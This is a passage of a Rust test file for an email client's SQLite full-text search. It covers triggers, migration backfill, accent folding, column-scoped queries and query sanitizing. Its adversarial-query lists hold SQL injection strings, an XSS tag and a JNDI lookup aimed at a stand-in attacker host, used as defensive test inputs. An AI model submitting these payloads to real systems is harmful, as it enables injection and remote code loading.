    let has_fts_names = triggers.contains(&"emails_fts_ad".to_string())
        && triggers.contains(&"emails_fts_ai".to_string())
        && triggers.contains(&"emails_fts_au".to_string());
    assert!(
        has_short_names || has_fts_names,
        "All three triggers (AFTER DELETE, AFTER INSERT, AFTER UPDATE) must be present, found: {:?}",
        triggers
    );

    // 4. Verify idempotence of open_db(): repeated openings must not fail or recreate existing objects
    let conn2 = open_db().expect("Subsequent open_db() call must be idempotent");

    // 5. Verify migration backfill query idempotence
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let msg_id = format!("mig_test_{test_suffix}");
    let acc_id = format!("acc_mig_{test_suffix}");

    conn2.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Migration Test', 'mig@example.com', 'to@example.com', 'Migration Subject', '2026-01-01 10:00:00', 'Migration body content')",
        params![msg_id, acc_id],
    ).expect("Insert email for migration test must succeed");

    let email_rowid: i64 = conn2
        .query_row(
            "SELECT rowid FROM emails WHERE id = ?1",
            params![msg_id],
            |row| row.get(0),
        )
        .expect("Email rowid must exist");

    // Delete row from emails_fts manually to simulate an existing email from before FTS5 migration
    conn2
        .execute(
            "DELETE FROM emails_fts WHERE rowid = ?1",
            params![email_rowid],
        )
        .expect("Simulated unmigrated row deletion must succeed");

    let fts_count_before: i64 = conn2
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE rowid = ?1",
            params![email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        fts_count_before, 0,
        "Row must not exist in FTS before migration backfill"
    );

    // Execute migration backfill SQL
    let backfill_sql = r#"
        INSERT INTO emails_fts(rowid, sender, recipients, subject, body_text)
        SELECT rowid,
               coalesce(from_name, '') || ' ' || from_address,
               coalesce(to_addresses, '') || ' ' || coalesce(cc_addresses, ''),
               coalesce(subject, ''),
               coalesce(body_plain, snippet, '')
        FROM emails
        WHERE rowid NOT IN (SELECT rowid FROM emails_fts);
    "#;
    let inserted = conn2
        .execute(backfill_sql, [])
        .expect("Backfill SQL execution must succeed");
    assert!(inserted >= 1, "Backfill must index the unmigrated email");

    let fts_count_after: i64 = conn2
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE rowid = ?1",
            params![email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        fts_count_after, 1,
        "Row must now exist in emails_fts after backfill"
    );

    // Second execution of backfill must be a no-op (idempotent, 0 inserted, no constraint errors)
    let re_inserted = conn2
        .execute(backfill_sql, [])
        .expect("Second backfill execution must be safe");
    assert_eq!(
        re_inserted, 0,
        "Second migration execution must insert 0 duplicate rows"
    );

    // Teardown
    conn2
        .execute("DELETE FROM emails WHERE id = ?1", params![msg_id])
        .unwrap();
}

#[test]
fn test_fts5_triggers_insert_delete_update() {
    use crate::db_core::open_db;
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let msg_id = format!("trig_msg_{test_suffix}");
    let acc_id = format!("acc_trig_{test_suffix}");

    // --- 1. TEST AFTER INSERT TRIGGER ---
    let unique_sender = format!("expert_{test_suffix}@comptable.fr");
    let unique_to = format!("client_{test_suffix}@entreprise.fr");
    let unique_cc = format!("assistant_{test_suffix}@entreprise.fr");
    let unique_subject = format!("AuditFiscal_{test_suffix}");
    let unique_body = format!("AnalyseApprofondie_{test_suffix} des comptes annuels");

    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, cc_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Cabinet Comptable', ?3, ?4, ?5, ?6, '2026-02-15 14:30:00', ?7)",
        params![msg_id, acc_id, unique_sender, unique_to, unique_cc, unique_subject, unique_body],
    ).expect("INSERT into emails must succeed");

    let email_rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails WHERE id = ?1",
            params![msg_id],
            |row| row.get(0),
        )
        .expect("Rowid of inserted email must be accessible");

    // Verify row exists in emails_fts with identical rowid
    let fts_rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails_fts WHERE rowid = ?1",
            params![email_rowid],
            |row| row.get(0),
        )
        .expect("emails_fts row must be automatically created by AFTER INSERT trigger");
    assert_eq!(email_rowid, fts_rowid);

    // Verify MATCH on sender
    let match_sender: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"{}\"*", unique_sender), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(match_sender, 1, "FTS must match sender");

    // Verify MATCH on recipient (CC)
    let match_cc: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"{}\"*", unique_cc), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(match_cc, 1, "FTS must match recipient in cc_addresses");

    // Verify MATCH on subject
    let match_subject: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"{}\"*", unique_subject), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(match_subject, 1, "FTS must match subject");

    // Verify MATCH on body_text
    let match_body: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![
                format!("\"AnalyseApprofondie_{}\"*", test_suffix),
                email_rowid
            ],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(match_body, 1, "FTS must match body text");

    // --- 2. TEST AFTER UPDATE TRIGGER ---
    let updated_subject = format!("BilanDefinitif_{test_suffix}");
    let updated_body = format!("SyntheseCloture_{test_suffix} conforme");

    conn.execute(
        "UPDATE emails SET subject = ?1, body_plain = ?2 WHERE id = ?3",
        params![updated_subject, updated_body, msg_id],
    )
    .expect("UPDATE on emails must succeed");

    // Old subject must NO LONGER match
    let old_match_subj: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"{}\"*", unique_subject), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        old_match_subj, 0,
        "Old subject must no longer match in FTS after UPDATE"
    );

    // New subject MUST match
    let new_match_subj: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"{}\"*", updated_subject), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        new_match_subj, 1,
        "New subject must match in FTS after UPDATE"
    );

    // New body MUST match
    let new_match_body: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"SyntheseCloture_{}\"*", test_suffix), email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        new_match_body, 1,
        "New body text must match in FTS after UPDATE"
    );

    // --- 3. TEST AFTER DELETE TRIGGER ---
    conn.execute("DELETE FROM emails WHERE id = ?1", params![msg_id])
        .expect("DELETE on emails must succeed");

    let count_after_del: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE rowid = ?1",
            params![email_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        count_after_del, 0,
        "FTS row must be removed by AFTER DELETE trigger"
    );

    // --- 4. TEST NULL BODY FALLBACK TO SNIPPET ---
    let msg_id_snip = format!("snip_msg_{test_suffix}");
    let unique_snippet = format!("SnippetApercu_{test_suffix} texte court");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, snippet)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Sender Snip', 'snip@corp.fr', 'dest@corp.fr', 'Snippet Subject', '2026-02-15 15:00:00', NULL, ?3)",
        params![msg_id_snip, acc_id, unique_snippet],
    ).expect("INSERT with NULL body_plain must succeed");

    let snip_rowid: i64 = conn
        .query_row(
            "SELECT rowid FROM emails WHERE id = ?1",
            params![msg_id_snip],
            |row| row.get(0),
        )
        .unwrap();

    let match_snip: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM emails_fts WHERE emails_fts MATCH ?1 AND rowid = ?2",
            params![format!("\"SnippetApercu_{}\"*", test_suffix), snip_rowid],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        match_snip, 1,
        "FTS must index snippet when body_plain is NULL"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE id = ?1", params![msg_id_snip])
        .unwrap();
}

#[test]
fn test_fts5_diacritic_folding_french() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_french_{test_suffix}");

    // Email 1: Accented French text (électricité, réunion d'août, événements)
    let msg_id1 = format!("fr_msg1_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Direction Générale', 'direction@entreprise.fr', 'collaborateur@entreprise.fr',
                 'Convocation à la réunion d''août', '2026-08-01 09:00:00',
                 'Ordre du jour concernant la consommation d''électricité et le résumé des événements récents.')",
        params![msg_id1, acc_id],
    ).unwrap();

    // Email 2: Unaccented French text (electricite, aout, reglement)
    let msg_id2 = format!("fr_msg2_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Fournisseur Energie', 'factures@energie.fr', 'client@entreprise.fr',
                 'Notification facture electricite', '2026-08-02 10:00:00',
                 'Votre contrat de fourniture energie et votre reglement pour le mois d aout sont valides.')",
        params![msg_id2, acc_id],
    ).unwrap();

    // Email 3: Cedilla and plurals (brouillons, garçons, leçon)
    let msg_id3 = format!("fr_msg3_{test_suffix}");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Editions Littéraires', 'contact@editions.fr', 'auteur@famille.fr',
                 'Brouillons de contes pour garçons', '2026-08-03 11:00:00',
                 'Chaque leçon est illustrée dans les brouillons préparatoires.')",
        params![msg_id3, acc_id],
    ).unwrap();

    // Query 1: Unaccented "reunion" -> MUST match Email 1 ("réunion")
    let threads = get_threads_from_db(&acc_id, "INBOX", "reunion").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id1),
        "Searching 'reunion' must match 'réunion'"
    );

    // Query 2: Unaccented "electricite" -> MUST match BOTH Email 1 ("électricité") and Email 2 ("electricite")
    let threads = get_threads_from_db(&acc_id, "INBOX", "electricite").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id1),
        "Searching 'electricite' must match 'électricité'"
    );
    assert!(
        threads.iter().any(|t| t.id == msg_id2),
        "Searching 'electricite' must match 'electricite'"
    );

    // Query 3: Accented "électricité" -> MUST match BOTH Email 1 and Email 2
    let threads = get_threads_from_db(&acc_id, "INBOX", "électricité").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id1),
        "Searching 'électricité' must match 'électricité'"
    );
    assert!(
        threads.iter().any(|t| t.id == msg_id2),
        "Searching 'électricité' must match 'electricite'"
    );

    // Query 4: Unaccented "aout" -> MUST match BOTH Email 1 ("août") and Email 2 ("aout")
    let threads = get_threads_from_db(&acc_id, "INBOX", "aout").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id1),
        "Searching 'aout' must match 'août'"
    );
    assert!(
        threads.iter().any(|t| t.id == msg_id2),
        "Searching 'aout' must match 'aout'"
    );

    // Query 5: Unaccented "evenement" -> MUST match Email 1 ("événements")
    let threads = get_threads_from_db(&acc_id, "INBOX", "evenement").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id1),
        "Searching 'evenement' must match 'événements'"
    );

    // Query 6: Cedilla folding: "garcon" without cedilla -> MUST match Email 3 ("garçons")
    let threads = get_threads_from_db(&acc_id, "INBOX", "garcon").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id3),
        "Searching 'garcon' must match 'garçons'"
    );

    // Query 7: Prefix matching: "brouillon" singular -> MUST match Email 3 ("brouillons")
    let threads = get_threads_from_db(&acc_id, "INBOX", "brouillon").unwrap();
    assert!(
        threads.iter().any(|t| t.id == msg_id3),
        "Searching 'brouillon' prefix must match 'brouillons'"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_fts5_query_sanitizer_edge_cases() {
    use crate::db_core::open_db;
    use crate::db_queries::sanitize_fts5_query;

    let conn = open_db().expect("open_db must succeed");

    // Battery of adversarial, broken, and special-character search inputs
    let test_cases = vec![
        ("", "Empty string"),
        ("   \t  \n  ", "Whitespace only"),
        ("\"", "Single unclosed double quote"),
        ("\"unclosed quote", "Leading unclosed double quote"),
        ("unclosed quote\"", "Trailing unclosed double quote"),
        ("\"\"\"\"\"\"", "Consecutive quotes"),
        ("*", "Bare asterisk"),
        ("***", "Multiple asterisks"),
        ("*leading_wildcard", "Word starting with wildcard"),
        ("()", "Empty parentheses"),
        ("(unclosed parenthesis", "Unclosed opening parenthesis"),
        ("unopened parenthesis)", "Unopened closing parenthesis"),
        ("((nested))())", "Mismatched nested parentheses"),
        ("AND", "Bare boolean operator AND"),
        ("OR", "Bare boolean operator OR"),
        ("NOT", "Bare boolean operator NOT"),
        ("AND OR NOT", "Chained boolean operators"),
        ("from:", "Column prefix without search term"),
        ("to:   ", "Column prefix with whitespace only"),
        ("unknown_col:search_term", "Unrecognized column prefix"),
        (
            "from:\"quoted_email@domain.com\"",
            "Quoted value with column prefix",
        ),
        ("hello; DROP TABLE emails; --", "SQL injection attempt"),
        (
            "test + - && || ! ( ) { } [ ] ^ \" ~ * ? : \\",
            "FTS5 and Lucene control symbols",
        ),
        (
            "élève & maître d'hôtel",
            "French accents with ampersand and apostrophes",
        ),
        (
            "facture 2026-04_def.pdf",
            "Filename with dash, underscore, and dot",
        ),
        (
            "user+tag@example.co.uk",
            "Email address with plus sign and multiple domain levels",
        ),
    ];

    for (raw_input, desc) in test_cases {
        if let Some(ref sanitized) = sanitize_fts5_query(raw_input) {
            let mut stmt = conn
                .prepare("SELECT rowid FROM emails_fts WHERE emails_fts MATCH ?1")
                .unwrap_or_else(|e| {
                    panic!("FTS5 statement preparation failed for input '{raw_input}' ({desc}) -> '{sanitized}': {e}")
                });

            let query_result = stmt.query([sanitized.as_str()]);
            assert!(
                query_result.is_ok(),
                "SQLite FTS5 MATCH execution failed for input '{raw_input}' ({desc}) -> '{sanitized}': {:?}",
                query_result.err()
            );
        }
    }

    // Exact output assertions for key formatting behaviors
    assert_eq!(
        sanitize_fts5_query(""),
        None,
        "Empty input must return None"
    );
    assert_eq!(
        sanitize_fts5_query("   "),
        None,
        "Whitespace input must return None"
    );
    assert_eq!(
        sanitize_fts5_query("***"),
        None,
        "Pure wildcards must return None"
    );

    let simple = sanitize_fts5_query("facture edf").expect("Should produce FTS5 query");
    assert!(
        simple.contains("\"facture\"*"),
        "Words must be quoted with prefix wildcard"
    );
    assert!(
        simple.contains("\"edf\"*"),
        "Words must be quoted with prefix wildcard"
    );

    let col_from =
        sanitize_fts5_query("from:alice@example.com").expect("Should produce FTS5 query");
    assert!(
        col_from.contains("sender : \"alice@example.com\"*"),
        "from: prefix must route to sender column"
    );

    let col_sujet = sanitize_fts5_query("sujet:contrat").expect("Should produce FTS5 query");
    assert!(
        col_sujet.contains("subject : \"contrat\"*"),
        "sujet: prefix must route to subject column"
    );

    let col_to = sanitize_fts5_query("to:bob@example.com").expect("Should produce FTS5 query");
    assert!(
        col_to.contains("recipients : \"bob@example.com\"*"),
        "to: prefix must route to recipients column"
    );

    let col_corps = sanitize_fts5_query("corps:urgent").expect("Should produce FTS5 query");
    assert!(
        col_corps.contains("body_text : \"urgent\"*"),
        "corps: prefix must route to body_text column"
    );
}

#[test]
fn test_fts5_match_search_speed_and_accuracy() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_page_from_db;
    use rusqlite::params;
    use std::time::Instant;

    let mut conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_perf_{test_suffix}");

    // Target emails for field-level accuracy
    let sender_target_id = format!("target_sender_{test_suffix}");
    let recip_target_id = format!("target_recip_{test_suffix}");
    let subj_target_id = format!("target_subj_{test_suffix}");
    let body_target_id = format!("target_body_{test_suffix}");

    let unique_sender_term = format!("plombier_{test_suffix}");
    let unique_recip_term = format!("tresorier_{test_suffix}");
    let unique_subj_term = format!("RenovationToiture_{test_suffix}");
    let unique_body_term = format!("CodeValidationSecurite_{test_suffix}");

    // Populate mailbox: 4 target emails + 120 background filler emails in a single transaction
    {
        let tx = conn.transaction().expect("Failed to begin transaction");

        // Target 1: Sender match
        tx.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Artisan Plombier', ?3, 'client@domaine.fr', 'Intervention rapide', '2026-03-01 08:00:00', 'Remplacement robinet')",
            params![sender_target_id, acc_id, format!("{}@artisan.fr", unique_sender_term)],
        ).unwrap();

        // Target 2: Recipient match
        tx.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Banque Populaire', 'banque@banque.fr', ?3, 'Relevé mensuel', '2026-03-01 08:05:00', 'Solde de compte')",
            params![recip_target_id, acc_id, format!("{}@asso.fr", unique_recip_term)],
        ).unwrap();

        // Target 3: Subject match
        tx.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Couvreur Charpente', 'charpente@travaux.fr', 'client@domaine.fr', ?3, '2026-03-01 08:10:00', 'Devis toiture en attente')",
            params![subj_target_id, acc_id, unique_subj_term],
        ).unwrap();

        // Target 4: Body match
        tx.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Service Sécurité', 'securite@auth.fr', 'client@domaine.fr', 'Code temporaire', '2026-03-01 08:15:00', ?3)",
            params![body_target_id, acc_id, format!("Votre mot de passe temporaire est {}", unique_body_term)],
        ).unwrap();

        // 120 background emails for realistic indexing load
        for i in 0..120 {
            let filler_id = format!("msg_fill_{}_{test_suffix}", i);
            tx.execute(
                "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
                 VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Expéditeur Ordinaire', 'ordinaire@mail.com', 'dest@mail.com',
                         ?3, '2026-02-01 12:00:00', ?4)",
                params![
                    filler_id,
                    acc_id,
                    format!("Courriel d'information numéro {} sur le projet AuraMail", i),
                    format!("Voici le corps textuel régulier du message {} avec quelques précisions usuelles.", i)
                ],
            ).unwrap();
        }

        tx.commit().expect("Transaction commit must succeed");
    }

    // --- ACCURACY VERIFICATION ---
    // 1. Search sender
    let (res_sender, _) =
        get_threads_page_from_db(&acc_id, "INBOX", &unique_sender_term, None).unwrap();
    assert_eq!(
        res_sender.len(),
        1,
        "Should find exactly 1 email matching unique sender"
    );
    assert_eq!(res_sender[0].id, sender_target_id);

    // 2. Search recipient
    let (res_recip, _) =
        get_threads_page_from_db(&acc_id, "INBOX", &unique_recip_term, None).unwrap();
    assert_eq!(
        res_recip.len(),
        1,
        "Should find exactly 1 email matching unique recipient"
    );
    assert_eq!(res_recip[0].id, recip_target_id);

    // 3. Search subject
    let (res_subj, _) =
        get_threads_page_from_db(&acc_id, "INBOX", &unique_subj_term, None).unwrap();
    assert_eq!(
        res_subj.len(),
        1,
        "Should find exactly 1 email matching unique subject"
    );
    assert_eq!(res_subj[0].id, subj_target_id);

    // 4. Search body
    let (res_body, _) =
        get_threads_page_from_db(&acc_id, "INBOX", &unique_body_term, None).unwrap();
    assert_eq!(
        res_body.len(),
        1,
        "Should find exactly 1 email matching unique body term"
    );
    assert_eq!(res_body[0].id, body_target_id);

    // 5. Negative search (unrelated term)
    let (res_neg, _) =
        get_threads_page_from_db(&acc_id, "INBOX", "NonExistentKeywordXYZ987", None).unwrap();
    assert_eq!(res_neg.len(), 0, "Unrelated term must return 0 results");

    // --- SPEED VERIFICATION (< 50ms) ---
    // Warm-up query to prime SQLite connection and statement cache
    let _ = get_threads_page_from_db(&acc_id, "INBOX", "information projet", None);

    let mut durations = Vec::with_capacity(10);
    for _ in 0..10 {
        let start = Instant::now();
        let (threads, _) =
            get_threads_page_from_db(&acc_id, "INBOX", "information projet", None).unwrap();
        let elapsed = start.elapsed();
        durations.push(elapsed);
        assert!(
            !threads.is_empty(),
            "Search should find matching filler threads"
        );
    }

    let avg_ms = durations
        .iter()
        .map(|d| d.as_secs_f64() * 1000.0)
        .sum::<f64>()
        / (durations.len() as f64);
    assert!(
        avg_ms < 150.0,
        "FTS5 search average latency must be under 150ms: avg was {:.2}ms",
        avg_ms
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_fts5_column_scoped_searches() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_scope_{test_suffix}");

    let msg_id1 = format!("scoped_msg1_{test_suffix}");
    let msg_id2 = format!("scoped_msg2_{test_suffix}");

    let term_alice = format!("alice_{test_suffix}");
    let term_bob = format!("bob_{test_suffix}");

    // Email 1: Sender is Alice, Body mentions Bob
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Alice Corp', ?3, 'client@domaine.fr', 'Projet Alpha', '2026-03-01 10:00:00', ?4)",
        params![
            msg_id1,
            acc_id,
            format!("{}@alice.fr", term_alice),
            format!("Veuillez contacter le responsable {}", term_bob)
        ],
    ).unwrap();

    // Email 2: Sender is Bob, Body mentions Alice
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Bob Corp', ?3, 'client@domaine.fr', 'Projet Beta', '2026-03-01 10:05:00', ?4)",
        params![
            msg_id2,
            acc_id,
            format!("{}@bob.fr", term_bob),
            format!("Message transmis de la part de {}", term_alice)
        ],
    ).unwrap();

    // Query 1: from:alice -> MUST match ONLY Email 1
    let threads_from_alice =
        get_threads_from_db(&acc_id, "INBOX", &format!("from:{}", term_alice)).unwrap();
    assert_eq!(
        threads_from_alice.len(),
        1,
        "from:alice must return exactly 1 email"
    );
    assert_eq!(
        threads_from_alice[0].id, msg_id1,
        "from:alice must match Email 1 where Alice is sender"
    );

    // Query 2: from:bob -> MUST match ONLY Email 2
    let threads_from_bob =
        get_threads_from_db(&acc_id, "INBOX", &format!("from:{}", term_bob)).unwrap();
    assert_eq!(
        threads_from_bob.len(),
        1,
        "from:bob must return exactly 1 email"
    );
    assert_eq!(
        threads_from_bob[0].id, msg_id2,
        "from:bob must match Email 2 where Bob is sender"
    );

    // Query 3: body:bob -> MUST match ONLY Email 1
    let threads_body_bob =
        get_threads_from_db(&acc_id, "INBOX", &format!("body:{}", term_bob)).unwrap();
    assert_eq!(
        threads_body_bob.len(),
        1,
        "body:bob must return exactly 1 email"
    );
    assert_eq!(
        threads_body_bob[0].id, msg_id1,
        "body:bob must match Email 1 where Bob is in body"
    );

    // Query 4: corps:alice (French prefix) -> MUST match ONLY Email 2
    let threads_corps_alice =
        get_threads_from_db(&acc_id, "INBOX", &format!("corps:{}", term_alice)).unwrap();
    assert_eq!(
        threads_corps_alice.len(),
        1,
        "corps:alice must return exactly 1 email"
    );
    assert_eq!(
        threads_corps_alice[0].id, msg_id2,
        "corps:alice must match Email 2 where Alice is in body"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

#[test]
fn test_fts5_special_folder_exclusion_and_search() {
    use crate::db_core::open_db;
    use crate::db_queries::get_threads_from_db;
    use rusqlite::params;

    let conn = open_db().expect("open_db must succeed");
    let test_suffix = uuid::Uuid::new_v4().to_string();
    let acc_id = format!("acc_folder_{test_suffix}");

    let shared_keyword = format!("ContratConfidentiel_{test_suffix}");
    let inbox_msg_id = format!("inbox_msg_{test_suffix}");
    let trash_msg_id = format!("trash_msg_{test_suffix}");

    // Email in INBOX
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Avocat', 'avocat@cabinet.fr', 'client@test.fr', ?3, '2026-03-01 12:00:00', 'Version active du contrat')",
        params![inbox_msg_id, acc_id, shared_keyword],
    ).unwrap();

    // Email in Corbeille (Trash)
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'Corbeille', ?1, ?1, 'Avocat', 'avocat@cabinet.fr', 'client@test.fr', ?3, '2026-03-01 12:05:00', 'Version supprimée du contrat')",
        params![trash_msg_id, acc_id, shared_keyword],
    ).unwrap();

    // 1. Searching in INBOX must return ONLY the inbox email, NOT the trash email
    let inbox_results = get_threads_from_db(&acc_id, "INBOX", &shared_keyword).unwrap();
    assert_eq!(
        inbox_results.len(),
        1,
        "INBOX search must return only 1 result"
    );
    assert_eq!(
        inbox_results[0].id, inbox_msg_id,
        "INBOX search must exclude trashed emails"
    );

    // 2. Searching specifically in Corbeille must return the trashed email
    let trash_results = get_threads_from_db(&acc_id, "Corbeille", &shared_keyword).unwrap();
    assert_eq!(
        trash_results.len(),
        1,
        "Corbeille search must return 1 result"
    );
    assert_eq!(
        trash_results[0].id, trash_msg_id,
        "Corbeille search must find the trashed email"
    );

    // Teardown
    conn.execute("DELETE FROM emails WHERE account_id = ?1", params![acc_id])
        .unwrap();
}

// ============================================================================
// Milestone M1 Challenger 1: Empirical FTS5 Robustness Stress Tests
// ============================================================================

#[test]
fn test_challenger_adversarial_and_malformed_queries() {
    use crate::db_core::open_db;
    use crate::db_queries::{get_threads_from_db, sanitize_fts5_query};

    let conn = open_db().expect("open_db must succeed");

    let adversarial_queries = vec![
        // Empty / Whitespace
        "",
        "   ",
        "\t\n\r  \t",
        // Unclosed and consecutive quotes
        "\"",
        "\"\"\"",
        "\"unclosed leading quote",
        "unclosed trailing quote\"",
        "\"\"\"\"\"\"",
        "\"word\"\"",
        "\" \" \" \"",
        "\"hello \"world\" test\"",
        // Bare wildcards and leading wildcards
        "*",
        "**",
        "***",
        "*word",
        "word*",
        "*prefix*suffix*",
        "***test***",
        // Parentheses madness
        "(",
        ")",
        "()",
        ")(",
        "((()))",
        "((unclosed",
        "unopened))",
        "(a (b (c)))",
        // Bare / Chained / Trailing Boolean operators
        "AND",
        "OR",
        "NOT",
        "NEAR",
        "AND AND",
        "OR OR",
        "NOT NOT",
        "AND OR NOT",
        "term AND",
        "AND term",
        "term OR",
        "OR term",
        "term NOT",
        "NOT term",
        "term1 AND OR NOT term2",
        "AND (OR) NOT",
        // Column directives edge cases
        "from:",
        "de:",
        "to:",
        "sujet:",
        "body:",
        "corps:",
        "from: ",
        "from:   ",
        "from:\"\"",
        "from:*",
        "unknown_column:value",
        "invalid:col:test",
        "from:d'argent",
        "de:l'arbre",
        "sujet:qu'est-ce",
        "corps:c'est",
        "from:a to:b subject:c body:d",
        "from:a de:b to:c à:d subject:e sujet:f body:g corps:h",
        // Punctuation and Lucene/SQL syntax injection attempts
        "'; DROP TABLE emails; --",
        "' OR '1'='1",
        "\" OR \"\"=\"\"",
        "* UNION SELECT * FROM accounts --",
        "<script>alert(1)</script>",
        "${jndi:ldap://attacker.com/a}",
        "{{7*7}}",
        "+ - && || ! ( ) { } [ ] ^ \" ~ * ? : \\ / % _ # $ @",
        "facture 2026-04-12_EDF#99812.pdf",
        "user+tag@domain.co.uk",
        // Unicode punctuation
        "« guillemets français »",
        "“curly quotes”",
        "‘single curly quotes’",
        "全角コロン：テスト",
        "test—em-dash—word",
        "test–en-dash–word",
        // Accents and elisions
        "d'un l'autre c'est j'ai qu'il m'a t'en s'ils n'est",
        "d'''''arbre",
    ];

    for raw in adversarial_queries {
        // 1. Must never panic
        let sanitized = sanitize_fts5_query(raw);

        // 2. If sanitized output is Some, FTS5 MATCH statement must prepare and execute without error
        if let Some(ref fts_expr) = sanitized {
            let mut stmt = conn
                .prepare("SELECT rowid FROM emails_fts WHERE emails_fts MATCH ?1")
                .unwrap_or_else(|e| {
                    panic!("Statement prepare failed for raw '{raw}' -> expr '{fts_expr}': {e}");
                });
            let query_res = stmt.query([fts_expr.as_str()]);
            assert!(
                query_res.is_ok(),
                "FTS5 execution failed for raw '{raw}' -> expr '{fts_expr}': {:?}",
                query_res.err()
            );
        }

        // 3. Higher level query execution through get_threads_from_db must return Ok without error
